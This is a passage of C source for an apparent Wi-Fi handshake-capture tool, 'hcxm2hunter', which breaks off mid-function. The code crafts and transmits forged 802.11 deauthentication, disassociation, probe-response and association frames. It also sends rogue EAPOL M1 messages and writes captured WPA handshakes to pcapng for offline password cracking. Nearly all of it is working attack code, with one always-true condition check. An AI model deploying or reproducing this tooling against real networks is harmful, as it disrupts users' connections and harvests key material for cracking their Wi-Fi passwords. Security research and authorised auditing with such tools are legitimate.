#define _GNU_SOURCE
#include <arpa/inet.h>
#include <endian.h>
#include <errno.h>
#include <getopt.h>
#include <inttypes.h>
#include <libgen.h>
#include <linux/filter.h>
#include <linux/genetlink.h>
#include <linux/if_packet.h>
#include <linux/limits.h>
#include <linux/nl80211.h>
#include <linux/rtnetlink.h>
#include <linux/version.h>
#include <net/ethernet.h>
#include <net/if.h>
#include <signal.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/epoll.h>
#include <sys/file.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/reboot.h> 
#include <sys/time.h>
#include <sys/timerfd.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <termios.h>
#include <unistd.h>

#include "include/types.h"
#include "include/byteorder.h"
#include "include/frames.h"
#include "include/ieee80211.h"
#include "include/pcapng.h"
#include "include/radiotap.h"
#include "include/raspberry.h"
#include "include/hcxm2hunter.h"
/*===========================================================================*/
/* global var */

static uid_t uid = 1000;
static pid_t pid = 0;
static pid_t sid = 0;
static unsigned int seed = 3;

static bool deauthflag = false;

static u16 nlfamily = 0;
static u32 nlseqcounter = 1;

static u16 eventflag = 0;

static int fd_socket_rx = 0;
static int fd_socket_tx = 0;
static int fd_socket_rt = 0;
static int fd_socket_nl = 0;
static int fd_pcapng = 0;
static int fd_timer1 = 0;
static int fd_timer2 = 0;
static int fd_timer3 = 0;
static int fd_timer4 = 0;
static int fd_timer5 = 0;

static time_t timer1_vsec = TIMER1_VSEC;
static time_t timer1_vnsec = TIMER1_VNSEC;
static time_t timer1_isec = TIMER1_ISEC;
static time_t timer1_insec = TIMER1_INSEC;

static time_t timer2_vsec = TIMER2_VSEC;
static time_t timer2_vnsec = TIMER2_VNSEC;
static time_t timer2_isec = TIMER2_ISEC;
static time_t timer2_insec = TIMER2_INSEC;

static time_t timer3_vsec = TIMER3_VSEC;
static time_t timer3_vnsec = TIMER3_VNSEC;
static time_t timer3_isec = TIMER3_ISEC;
static time_t timer3_insec = TIMER3_INSEC;

static time_t timer4_vsec = TIMER4_VSEC;
static time_t timer4_vnsec = TIMER4_VNSEC;
static time_t timer4_isec = TIMER4_ISEC;
static time_t timer4_insec = TIMER4_INSEC;

static int fi = 0;
static frequencylist_t *frequencylist;
static essidl_t *essidl = NULL;
static bssidl_t *bssidl = NULL;

static u64 prtimestamp = 1;

static u16 seqcounter0 = 0; /* proberequest */
static u16 seqcounter1 = 0; /* proberesponse */
static u16 seqcounter2 = 0; /* authenticationrequest */
static u16 seqcounter3 = 0; /* authenticationresponse */
static u16 seqcounter4 = 0; /* associationresponse */
static u16 seqcounter5 = 0; /* reassociationresponse */
static u16 seqcounter6 = 0; /* eapol m1 */
static u16 seqcounter7 = 0; /* deauthentication disassociation fm AP */
static u16 seqcounter8 = 0; /* deauthentication disassociation fm CL */
static u16 seqcounter9 = 0; /* associationrequest */
static u16 seqassociation = 0;
static u16 seqreassociation = 0;
static u16 seqauthentication = 0;
static u16 seqaction = 0;
static ssize_t packetlen = 0;
static rth_t *rth = NULL;
static u8 *packetptr = NULL;
static u16 ieee82011len = 0;
static u8 *ieee82011ptr = NULL;
static u16 payloadlen = 0;
static u8 *payloadptr = NULL;
static ieee80211_mac_t *macfrx = NULL;
static u8 *llcptr = NULL;
static ieee80211_llc_t *llc = NULL;
static u16 eapauthlen = 0;
static ieee80211_eapauth_t *eapauth;
static u16 eapauthpllen = 0;
static u8 *eapauthplptr = NULL;
static u16 eapolpllen = 0;
static u8 *eapolplptr = NULL;
static ieee80211_wpakey_t *wpakey;
static u16 keyinfo = 0;
static u8 kdv = 0;

static u32 errorcount = 0;
static u32 errortxcount = 0;

static u32 ouiclrg = 0;
static u32 nicclrg = 0;
static u32 ouiaprg = 0;
static u32 nicaprg = 0;
static u64 replaycountrg = 0;

static u16 modinterval = MOD_INTERVAL;

static time_t seclastm1 = 0;
static time_t seclastm2 = 0;
static time_t seclastm3 = 0;

static u64 rc1last = 0;
static u64 rc2last = 0;
static u64 rc3last = 0;
static u64 rc4last = 0;

static u8 kdv1last = 0;
static u8 kdv2last = 0;
static u8 kdv3last = 0;

static struct timespec tsakt = { 0 };

static enhanced_packet_block_t *epbhdr = NULL;

static bool holdfrequencyflag = false;
static bool rdsflag = false;

static const u8 regdbin[] = { "DE" };

static const u32 frequencies[] =
{
2412, 2417, 2422, 2427, 2432, 2437, 2442, 2447, 2452, 2457, 2462, 2467, 2472, 2484,
5180, 5200, 5220, 5240, 5260, 5280, 5300, 5320, 5500, 5520, 5540, 5560, 5580,
5600, 5620, 5640, 5660, 5680, 5700, 5720, 5745, 5765, 5785, 5805, 5825, 5845, 5865,
5885,
5935, 5955, 5975, 5995, 6015, 6035, 6055, 6075, 6095, 6115, 6135, 6155, 6175, 6195,
6215, 6235, 6255, 6275, 6295, 6315, 6335, 6355, 6375, 6395, 6415, 6435, 6455, 6475,
6495, 6515, 6535, 6555, 6575, 6595, 6615, 6635, 6655, 6675, 6695, 6715, 6735, 6755,
6775, 6795, 6815, 6835, 6855, 6875, 6895, 6915, 6935, 6955, 6975, 6995, 7015, 7035,
7055, 7075, 7095, 7115
};

static const char *preinitessid[] =
{
"home", "Home", "internet", "Internet"
};

static struct tpacket_stats lStats = { 0 };
static socklen_t lStatsLength = sizeof(lStats);

static u8 macclrg[ETH_ALEN];
static u8 macclsaerg[ETH_ALEN];
static u8 macaprg[ETH_ALEN];

static u8 anoncerg[32] = { 0 };
static u8 snoncerg[32] = { 0 };

static u8 macaplast[ETH_ALEN] = { 0 };
static u8 maccllast[ETH_ALEN] = { 0 };
static u8 keymiclast[KEYMIC_MAX] = { 0 };
static u8 anoncelast[4] = { 0 };

static struct sock_fprog bpf = { 0 };

static interface_t interfaceakt = { 0 };

static u8 nltxbuffer[NLTX_SIZE] = { 0 };
static u8 nlrxbuffer[NLRX_SIZE] = { 0 };

static u8 epb[SNAPLEN] = { 0 };
/*===========================================================================*/
static u16 addoption(u8 *posopt, u16 optioncode, u16 optionlen, char *option)
{
static u16 padding;
static option_header_t *optionhdr;

if (optionlen == 0) return 0;
optionhdr = (option_header_t*)posopt;
optionhdr->option_code = optioncode;
optionhdr->option_length = optionlen;
padding = (4 - (optionlen % 4)) % 4;
memset(optionhdr->option_data, 0, optionlen + padding);
memcpy(optionhdr->option_data, option, optionlen);
return optionlen + padding + 4;
}
/*---------------------------------------------------------------------------*/
static u16 addcustomoption(u8 *pospt)
{
static u16 colen;
static option_header_t *optionhdr;
static optionfield64_t *of;

optionhdr = (option_header_t*)pospt;
optionhdr->option_code = SHB_CUSTOM_OPT;
colen = OH_SIZE;
memcpy(pospt + colen, &hcxmagic, 4);
colen += 4;
memcpy(pospt + colen, &hcxmagic, 32);
colen += 32;
colen += addoption(pospt +colen, OPTIONCODE_MACAP, 6, (char*)macaprg);
of = (optionfield64_t*)(pospt + colen);
of->option_code = OPTIONCODE_RC;
of->option_length = 8;
of->option_value = replaycountrg;
colen += 12;
colen += addoption(pospt + colen, OPTIONCODE_ANONCE, 32, (char*)anoncerg);
colen += addoption(pospt + colen, OPTIONCODE_MACCLIENT, 6, (char*)macclrg);
colen += addoption(pospt + colen, OPTIONCODE_SNONCE, 32, (char*)snoncerg);
colen += addoption(pospt + colen, OPTIONCODE_WEAKCANDIDATE, 8, "12345678");
colen += addoption(pospt + colen, 0, 0, NULL);
optionhdr->option_length = colen - OH_SIZE;
return colen;
}
/*---------------------------------------------------------------------------*/
static bool writecb(void)
{
static ssize_t cblen;
static custom_block_t *cbhdr;
static optionfield64_t *of;
static total_length_t *totallength;
static u8 cb[PCAPNG_BLOCK_SIZE];

memset(cb, 0, PCAPNG_BLOCK_SIZE);
cbhdr = (custom_block_t*)cb;
cblen = CB_SIZE;
cbhdr->block_type = CBID;
cbhdr->total_length = CB_SIZE;
memcpy(cbhdr->pen, hcxmagic, 4);
memcpy(cbhdr->hcxm, hcxmagic, 32);
cblen += addoption(cb + cblen, OPTIONCODE_MACAP, 6, (char*)macaprg);
of = (optionfield64_t*)(cb + cblen);
of->option_code = OPTIONCODE_RC;
of->option_length = 8;
of->option_value = replaycountrg;
cblen += 12;
cblen += addoption(cb + cblen, OPTIONCODE_ANONCE, 32, (char*)anoncerg);
cblen += addoption(cb + cblen, OPTIONCODE_MACCLIENT, 6, (char*)macclrg);
cblen += addoption(cb + cblen, OPTIONCODE_SNONCE, 32, (char*)snoncerg);
cblen += addoption(cb + cblen, OPTIONCODE_WEAKCANDIDATE, 8, "12345678");
cblen += addoption(cb + cblen, 0, 0, NULL);
totallength = (total_length_t*)(cb + cblen);
cblen += TOTAL_SIZE;
cbhdr->total_length = cblen;
totallength->total_length = cblen;
if(write(fd_pcapng, cb, cblen) != cblen) return false;
return true;
}
/*---------------------------------------------------------------------------*/
static bool writeidb(void)
{
static ssize_t idblen;
static interface_description_block_t *idbhdr;
static total_length_t *totallength;
static char tr[1];
static u8 idb[PCAPNG_BLOCK_SIZE];

memset(idb, 0, PCAPNG_BLOCK_SIZE);
idblen = IDB_SIZE;
idbhdr = (interface_description_block_t*)idb;
idbhdr->block_type = IDBID;
idbhdr->linktype = DLT_IEEE802_11_RADIO;
idbhdr->reserved = 0;
idbhdr->snaplen = SNAPLEN;
idblen += addoption(idb + idblen, IF_NAME, strlen(interfaceakt.ifnam), interfaceakt.ifnam);
idblen += addoption(idb + idblen, IF_MACADDR, 6, (char*)interfaceakt.hwmac);
tr[0] = TSRESOL_NSEC;
idblen += addoption(idb + idblen, IF_TSRESOL, 1, tr);
idblen += addoption(idb + idblen, SHB_EOC, 0, NULL);
totallength = (total_length_t*)(idb + idblen);
idblen += TOTAL_SIZE;
idbhdr->total_length = idblen;
totallength->total_length = idblen;
if(write(fd_pcapng, idb, idblen) != idblen) return false;
return true;
}
/*---------------------------------------------------------------------------*/
static bool writeshb(void)
{
static ssize_t shblen;
static section_header_block_t *shbhdr;
static total_length_t *totallength;
static struct utsname unameData;
static char sysinfo[SHB_SYSINFO_LEN];
static u8 shb[PCAPNG_BLOCK_SIZE];

memset(shb, 0, PCAPNG_BLOCK_SIZE);
shblen = SHB_SIZE;
shbhdr = (section_header_block_t*)shb;
shbhdr->block_type = PCAPNGBLOCKTYPE;
shbhdr->byte_order_magic = PCAPNGMAGICNUMBER;
shbhdr->major_version = PCAPNG_MAJOR_VER;
shbhdr->minor_version = PCAPNG_MINOR_VER;
shbhdr->section_length = -1;
if(uname(&unameData) == 0)
	{
	shblen += addoption(shb + shblen, SHB_HARDWARE, strlen(unameData.machine), unameData.machine);
	snprintf(sysinfo, SHB_SYSINFO_LEN, "%s %s", unameData.sysname, unameData.release);
	shblen += addoption(shb + shblen, SHB_OS, strlen(sysinfo), sysinfo);
	snprintf(sysinfo, SHB_SYSINFO_LEN, "hcxm2hunter %s", VERSION_TAG);
	shblen += addoption(shb + shblen, SHB_USER_APPL, strlen(sysinfo), sysinfo);
	}
shblen += addcustomoption(shb + shblen);
shblen += addoption(shb +shblen, SHB_EOC, 0, NULL);
totallength = (total_length_t*)(shb + shblen);
shblen += TOTAL_SIZE;
shbhdr->total_length = shblen;
totallength->total_length = shblen;
if(write(fd_pcapng, shb, shblen) != shblen) return false;
return true;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void writeepb(void)
{
static ssize_t epblen;
static u16 padding;
static total_length_t *totallength;
static u64 tspcapng;

epbhdr = (enhanced_packet_block_t*)epb;
epblen = EPB_SIZE;
epbhdr->block_type = EPBID;
epbhdr->interface_id = 0;
epbhdr->cap_len = packetlen;
epbhdr->org_len = packetlen;
tspcapng = ((u64)tsakt.tv_sec * 1000000000ULL) + tsakt.tv_nsec;
epbhdr->timestamp_high = tspcapng >> 32;
epbhdr->timestamp_low = (u32)tspcapng & 0xffffffff;
padding = (4 - (epbhdr->cap_len % 4)) % 4;
epblen += packetlen;
memset(epb + epblen, 0, padding);
epblen += padding;
epblen += addoption(epb + epblen, SHB_EOC, 0, NULL);
totallength = (total_length_t*)(epb + epblen);
epblen += TOTAL_SIZE;
epbhdr->total_length = epblen;
totallength->total_length = epblen;
if(write(fd_pcapng, epb, epblen) != epblen) errorcount += 1;
return;
}
/*===========================================================================*/
static inline __attribute__((always_inline)) void send_deauthentication3(u8 *mc, u8 *ma)
{
APFMCL3(&tx_deauthentication3, mc, ma);
ADDSEQUENCENR(tx_deauthentication3, seqcounter8);
if(seqcounter8 > 4095) seqcounter8 = 0;
if(write(fd_socket_tx, &tx_deauthentication3, sizeof(tx_deauthentication3)) != sizeof(tx_deauthentication3)) errortxcount += 1;
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void send_deauthentication6(u8 *mc, u8 *ma)
{
CLFMAP3(&tx_deauthentication6, mc, ma);
ADDSEQUENCENR(tx_deauthentication6, seqcounter7);
if(seqcounter7 > 4095) seqcounter7 = 0;
if(write(fd_socket_tx, &tx_deauthentication6, sizeof(tx_deauthentication6)) != sizeof(tx_deauthentication6)) errortxcount += 1;
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void send_disassociation1(u8 *mc, u8 *ma)
{
CLFMAP3(&tx_disassociation1, mc, ma);
ADDSEQUENCENR(tx_disassociation1, seqcounter7);
if(seqcounter7 > 4095) seqcounter7 = 0;
if(write(fd_socket_tx, &tx_disassociation1, sizeof(tx_disassociation1)) != sizeof(tx_disassociation1)) errortxcount += 1;
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void send_disassociation7(u8 *mc, u8 *ma)
{
CLFMAP3(&tx_disassociation7, mc, ma);
ADDSEQUENCENR(tx_disassociation7, seqcounter7);
if(seqcounter7 > 4095) seqcounter7 = 0;
if(write(fd_socket_tx, &tx_disassociation7, sizeof(tx_disassociation7)) != sizeof(tx_disassociation7)) errortxcount += 1;
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void send_disassociation8(u8 *mc, u8 *ma)
{
APFMCL3(&tx_disassociation8, mc, ma);
ADDSEQUENCENR(tx_disassociation8, seqcounter8);
if(seqcounter8 > 4095) seqcounter8 = 0;
if(write(fd_socket_tx, &tx_disassociation8, sizeof(tx_disassociation8)) != sizeof(tx_disassociation8)) errortxcount += 1;
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void send_disassociation34(u8 *mc, u8 *ma)
{
CLFMAP3(&tx_disassociation34, mc, ma);
ADDSEQUENCENR(tx_disassociation34, seqcounter7);
if(seqcounter7 > 4095) seqcounter7 = 0;
if(write(fd_socket_tx, &tx_disassociation34, sizeof(tx_disassociation34)) != sizeof(tx_disassociation34)) errortxcount += 1;
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void send_proberequest(void)
{
ADDSEQUENCENR(tx_proberequest, seqcounter0);
if(seqcounter0 > 4095) seqcounter0 = 0;
tx_proberequest[56] = (uint8_t)(frequencylist + fi)->channel;
if(write(fd_socket_tx, &tx_proberequest, sizeof(tx_proberequest)) != sizeof(tx_proberequest)) errortxcount += 1;
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void send_proberesponse(u8 *mc, u8 *ma, u8 el, u8 *es)
{
CLFMAP3(&tx_proberesponse_head, mc, ma);
tx_proberesponse_head[49] = el;
memcpy(&tx_proberesponse_head[50], es, el);
ADDSEQUENCENR(tx_proberesponse_head, seqcounter1);
if(seqcounter1 > 4095) seqcounter1 = 0;
ADDCHANNEL(tx_proberesponse_wpa12_short, (frequencylist + fi)->channel);
ADDTIMESTAMP
memcpy(&tx_proberesponse_head[PROBERESPONSEHEAD_SIZE + el], tx_proberesponse_wpa12_short, PROBERESPONSE_WAP12_SHORT_SIZE);
if(write(fd_socket_tx, &tx_proberesponse_head, PROBERESPONSEHEAD_SIZE + el + PROBERESPONSE_WAP12_SHORT_SIZE) != (PROBERESPONSEHEAD_SIZE + el + PROBERESPONSE_WAP12_SHORT_SIZE)) errortxcount += 1;
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void send_authenticationrequest(u8 *mc, u8 *ma)
{
APFMCL3(&tx_authenticationrequest, mc, ma);
ADDSEQUENCENR(tx_authenticationrequest, seqcounter2);
if(seqcounter2 > 4095) seqcounter2 = 9;
if(write(fd_socket_tx, &tx_authenticationrequest, sizeof(tx_authenticationrequest)) != sizeof(tx_authenticationrequest)) errortxcount += 1;
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void send_authenticationsaerequest(u8 *mc, u8 *ma)
{
APFMCL3(&tx_authenticationsaerequest, mc, ma);
ADDSEQUENCENR(tx_authenticationsaerequest, seqcounter2);
if(seqcounter2 > 4095) seqcounter2 = 9;
if(write(fd_socket_tx, &tx_authenticationsaerequest, sizeof(tx_authenticationsaerequest)) != sizeof(tx_authenticationsaerequest)) errortxcount += 1;
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void send_authenticationresponse(u8 *mc, u8 *ma)
{
CLFMAP3(&tx_authenticationresponse, mc, ma);
ADDSEQUENCENR(tx_authenticationresponse, seqcounter3);
if(seqcounter3 > 4095) seqcounter3 = 9;
if(write(fd_socket_tx, &tx_authenticationresponse, sizeof(tx_authenticationresponse)) != sizeof(tx_authenticationresponse)) errortxcount += 1;
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void send_reassociationresponse(u8 *mc, u8 *ma)
{
CLFMAP3(&tx_reassociationresponse, mc, ma);
ADDSEQUENCENR(tx_reassociationresponse, seqcounter5);
if(seqcounter5 > 4095) seqcounter5 = 0;
if(write(fd_socket_tx, &tx_reassociationresponse, sizeof(tx_reassociationresponse)) != sizeof(tx_reassociationresponse)) errortxcount += 1;
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void send_associationrequest(bd_t *bd)
{

if((bd->rsninfo & RSN_AKM_PSK) ==  0) return;
if((bd->rsninfo & RSN_PCS_CCMP) == 0) return;
if((bd->rsninfo & RSN_GCS_CCMP) == RSN_GCS_CCMP)
	{
	APFMCL3(&tx_associationrequest_head, macclrg, macfrx->addr3);
	ADDSEQUENCENR(tx_associationrequest_head, seqcounter9);
	if(seqcounter9 > 4095) seqcounter9 = 0;
	tx_associationrequest_head[41] = bd->len;
	memcpy(&tx_associationrequest_head[42], bd->essid, bd->len);
	memcpy(&tx_associationrequest_head[42 + bd->len], tx_associationrequest_ccmp_ccmp, ASSOCIATIONREQUEST_CCMP_CCMP_SIZE);
	if(write(fd_socket_tx, &tx_associationrequest_head, ASSOCIATIONREQUESTHEAD_SIZE + bd->len + ASSOCIATIONREQUEST_CCMP_CCMP_SIZE) != (ASSOCIATIONREQUESTHEAD_SIZE + bd->len + ASSOCIATIONREQUEST_CCMP_CCMP_SIZE)) errortxcount += 1;
	}
else if((bd->rsninfo & RSN_GCS_TKIP) == RSN_GCS_TKIP)
	{
	APFMCL3(&tx_associationrequest_head, macclrg, macfrx->addr3);
	ADDSEQUENCENR(tx_associationrequest_head, seqcounter9);
	if(seqcounter9 > 4095) seqcounter9 = 0;
	tx_associationrequest_head[41] = bd->len;
	memcpy(&tx_associationrequest_head[42], bd->essid, bd->len);
	memcpy(&tx_associationrequest_head[42 + bd->len], tx_associationrequest_tkip_ccmp, ASSOCIATIONREQUEST_TKIP_CCMP_SIZE);
	if(write(fd_socket_tx, &tx_associationrequest_head, ASSOCIATIONREQUESTHEAD_SIZE + bd->len + ASSOCIATIONREQUEST_TKIP_CCMP_SIZE) != (ASSOCIATIONREQUESTHEAD_SIZE + bd->len + ASSOCIATIONREQUEST_TKIP_CCMP_SIZE)) errortxcount += 1;
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void send_associationresponse(u8 *mc, u8 *ma)
{
CLFMAP3(&tx_associationresponse, mc, ma);
ADDSEQUENCENR(tx_associationresponse, seqcounter4);
if(seqcounter4 > 4095) seqcounter4 = 0;
if(write(fd_socket_tx, &tx_associationresponse, sizeof(tx_associationresponse)) != sizeof(tx_associationresponse)) errortxcount += 1;
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void send_eapolm1_wpa1(u8 *mc, u8 *ma)
{
CLFMAP3M1(&tx_eapolm1_wpa1, mc, ma);
ADDSEQUENCENRM1(tx_eapolm1_wpa1, seqcounter6);
if(seqcounter6 > 4095) seqcounter6 = 0;
if(write(fd_socket_tx, &tx_eapolm1_wpa1[EAPOLM1_OFFSET], EAPOLM1_SIZE) != EAPOLM1_SIZE) errortxcount += 1;
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void send_eapolm1_wpa2v3(u8 *mc, u8 *ma)
{
CLFMAP3M1(&tx_eapolm1_wpa2v3, mc, ma);
ADDSEQUENCENRM1(tx_eapolm1_wpa2v3, seqcounter6);
if(seqcounter6 > 4095) seqcounter6 = 0;
if(write(fd_socket_tx, &tx_eapolm1_wpa2v3[EAPOLM1_OFFSET], EAPOLM1_SIZE) != EAPOLM1_SIZE) errortxcount += 1;
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void send_eapolm1_wpa2(u8 *mc, u8 *ma)
{
CLFMAP3M1(&tx_eapolm1_wpa2, mc, ma);
ADDSEQUENCENRM1(tx_eapolm1_wpa2, seqcounter6);
if(seqcounter6 > 4095) seqcounter6 = 0;
if(write(fd_socket_tx, &tx_eapolm1_wpa2[EAPOLM1_OFFSET], EAPOLM1_SIZE) != EAPOLM1_SIZE) errortxcount += 1;
return;
}
/*===========================================================================*/
static inline __attribute__((always_inline)) void process80211eapol_m4(void)
{
static size_t i;

writeepb();
for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) return;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN) != 0) continue;
	(bssidl + i)->sec = tsakt.tv_sec;
	(bssidl + i)->bd->seccl = tsakt.tv_sec;
	memcpy((bssidl + i)->bd->maccl, macfrx->addr2, ETH_ALEN);
	if((kdv >= 1) || (kdv <=3))
		{
		rc4last = __hcx64be(wpakey->replaycount);
		if(tsakt.tv_sec - seclastm1 > 1) return;
		if(tsakt.tv_sec - seclastm2 > 1) return;
		if(tsakt.tv_sec - seclastm3 > 1) return;
		if(kdv != kdv1last) return;
		if(kdv != kdv2last) return;
		if(kdv != kdv3last) return;
		if(rc4last != rc1last + 1) return;
		if(rc4last != rc2last + 1) return;
		if(rc4last != rc3last) return;
		if(memcmp(macfrx->addr1, macaplast, ETH_ALEN) != 0) return;
		if(memcmp(macfrx->addr2, maccllast, ETH_ALEN) != 0) return;
		(bssidl + i)->bd->status |= STAT_M4;
		if(rdsflag == true) fprintf(stdout, "M1234|%02x%02x%02x%02x%02x%02x|%02x%02x%02x%02x%02x%02x\n",
				macfrx->addr2[0], macfrx->addr2[1], macfrx->addr2[2], macfrx->addr2[3], macfrx->addr2[4], macfrx->addr2[5],
				macfrx->addr3[0], macfrx->addr3[1], macfrx->addr3[2], macfrx->addr3[3], macfrx->addr3[4], macfrx->addr3[5]);
		}
	return;
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211eapol_m3(void)
{
static size_t i;

writeepb();
for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) return;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN) != 0) continue;
	(bssidl + i)->sec = tsakt.tv_sec;
	(bssidl + i)->bd->seccl = tsakt.tv_sec;
	memcpy((bssidl + i)->bd->maccl, macfrx->addr1, ETH_ALEN);
	if((kdv >= 1) || (kdv <=3))
		{
		seclastm3 = tsakt.tv_sec;
		kdv3last = kdv;
		rc3last = __hcx64be(wpakey->replaycount);
		if(tsakt.tv_sec - seclastm1 > 1) return;
		if(tsakt.tv_sec - seclastm2 > 1) return;
		if(kdv3last != kdv1last) return;
		if(kdv3last != kdv2last) return;
		if(rc3last != rc1last + 1) return;
		if(rc3last != rc2last + 1) return;
		if(memcmp(&wpakey->nonce[28], anoncelast, 4) != 0) return;
		if(memcmp(macfrx->addr2, macaplast, ETH_ALEN) != 0) return;
		if(memcmp(macfrx->addr1, maccllast, ETH_ALEN) != 0) return;
		if(rdsflag == true) fprintf(stdout, "M123 |%02x%02x%02x%02x%02x%02x|%02x%02x%02x%02x%02x%02x\n",
				macfrx->addr1[0], macfrx->addr1[1], macfrx->addr1[2], macfrx->addr1[3], macfrx->addr1[4], macfrx->addr1[5],
				macfrx->addr3[0], macfrx->addr3[1], macfrx->addr3[2], macfrx->addr3[3], macfrx->addr3[4], macfrx->addr3[5]);
		}
	return;
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211eapol_m2rg(void)
{
static enhanced_packet_block_t *epbwpahdr;
static u64 tspcapng;

if(memcmp(wpakey->keymic, keymiclast, KEYMIC_MAX) == 0) return;
memcpy(keymiclast, wpakey->keymic, KEYMIC_MAX);
if(kdv == 2)
	{
	epbwpahdr = (enhanced_packet_block_t*)tx_eapolm1_wpa2;
	tspcapng = ((u64)(tsakt.tv_sec * 1000000000ULL) + tsakt.tv_nsec - 1);
	epbwpahdr->timestamp_high = tspcapng >> 32;
	epbwpahdr->timestamp_low = (u32)tspcapng & 0xffffffff;
	CLFMAP3M1(&tx_eapolm1_wpa2, macfrx->addr2, macfrx->addr3);
	if(write(fd_pcapng, tx_eapolm1_wpa2, sizeof(tx_eapolm1_wpa2)) != sizeof(tx_eapolm1_wpa2)) errorcount += 1;
	}
else if(kdv == 1)
	{
	epbwpahdr = (enhanced_packet_block_t*)tx_eapolm1_wpa1;
	tspcapng = ((u64)(tsakt.tv_sec * 1000000000ULL) + tsakt.tv_nsec - 1);
	epbwpahdr->timestamp_high = tspcapng >> 32;
	epbwpahdr->timestamp_low = (u32)tspcapng & 0xffffffff;
	CLFMAP3M1(&tx_eapolm1_wpa1, macfrx->addr2, macfrx->addr3);
	if(write(fd_pcapng, tx_eapolm1_wpa1, sizeof(tx_eapolm1_wpa1)) != sizeof(tx_eapolm1_wpa1)) errorcount += 1;
	}
else if(kdv == 3)
	{
	epbwpahdr = (enhanced_packet_block_t*)tx_eapolm1_wpa2v3;
	tspcapng = ((u64)(tsakt.tv_sec * 1000000000ULL) + tsakt.tv_nsec - 1);
	epbwpahdr->timestamp_high = tspcapng >> 32;
	epbwpahdr->timestamp_low = (u32)tspcapng & 0xffffffff;
	CLFMAP3M1(&tx_eapolm1_wpa2v3, macfrx->addr2, macfrx->addr3);
	if(write(fd_pcapng, tx_eapolm1_wpa2v3, sizeof(tx_eapolm1_wpa2v3)) != sizeof(tx_eapolm1_wpa2v3)) errorcount += 1;
	}
else return;
writeepb();
if(rdsflag == true) fprintf(stdout, "M12RG|%02x%02x%02x%02x%02x%02x|%02x%02x%02x%02x%02x%02x\n",
				macfrx->addr2[0], macfrx->addr2[1], macfrx->addr2[2], macfrx->addr2[3], macfrx->addr2[4], macfrx->addr2[5],
				macfrx->addr3[0], macfrx->addr3[1], macfrx->addr3[2], macfrx->addr3[3], macfrx->addr3[4], macfrx->addr3[5]);
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211eapol_m2(void)
{
static size_t i;

writeepb();
for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) return;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN) != 0) continue;
	(bssidl + i)->sec = tsakt.tv_sec;
	(bssidl + i)->bd->seccl = tsakt.tv_sec;
	memcpy((bssidl + i)->bd->maccl, macfrx->addr2, ETH_ALEN);
	if((kdv >= 1) || (kdv <=3))
		{
		seclastm2 = tsakt.tv_sec;
		kdv2last = kdv;
		rc2last = __hcx64be(wpakey->replaycount);
		if(kdv2last != kdv1last) return;
		if(tsakt.tv_sec - seclastm1 > 1) return;
		if(rc2last != rc1last) return;
		if(memcmp(macfrx->addr1, macaplast, ETH_ALEN) != 0) return;
		if(memcmp(macfrx->addr2, maccllast, ETH_ALEN) != 0) return;
		if(rdsflag == true) fprintf(stdout, "M12  |%02x%02x%02x%02x%02x%02x|%02x%02x%02x%02x%02x%02x\n",
				macfrx->addr2[0], macfrx->addr2[1], macfrx->addr2[2], macfrx->addr2[3], macfrx->addr2[4], macfrx->addr2[5],
				macfrx->addr3[0], macfrx->addr3[1], macfrx->addr3[2], macfrx->addr3[3], macfrx->addr3[4], macfrx->addr3[5]);
		}
	return;
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211eapol_m1(void)
{
static size_t i;
static ieee80211_pmkid_t *pmkid;

if(memcmp(macfrx->addr1, macclrg, ETH_ALEN) != 0) writeepb();
for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) return;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN) != 0) continue;
	(bssidl + i)->sec = tsakt.tv_sec;
	(bssidl + i)->bd->seccl = tsakt.tv_sec;
	memcpy((bssidl + i)->bd->maccl, macfrx->addr1, ETH_ALEN);
	if((kdv >= 1) || (kdv <=3))
		{
		seclastm1 = tsakt.tv_sec;
		kdv1last = kdv;
		rc1last = __hcx64be(wpakey->replaycount);
		memcpy(macaplast, macfrx->addr3, ETH_ALEN);
		memcpy(maccllast, macfrx->addr1, ETH_ALEN);
		memcpy(anoncelast, &wpakey->nonce[28], 4);
		if((((bssidl + i)->bd->status & STAT_M1) == 0) && ((memcmp(macfrx->addr1, macclrg, ETH_ALEN) == 0))) writeepb();
		(bssidl + i)->bd->status |= STAT_M1;
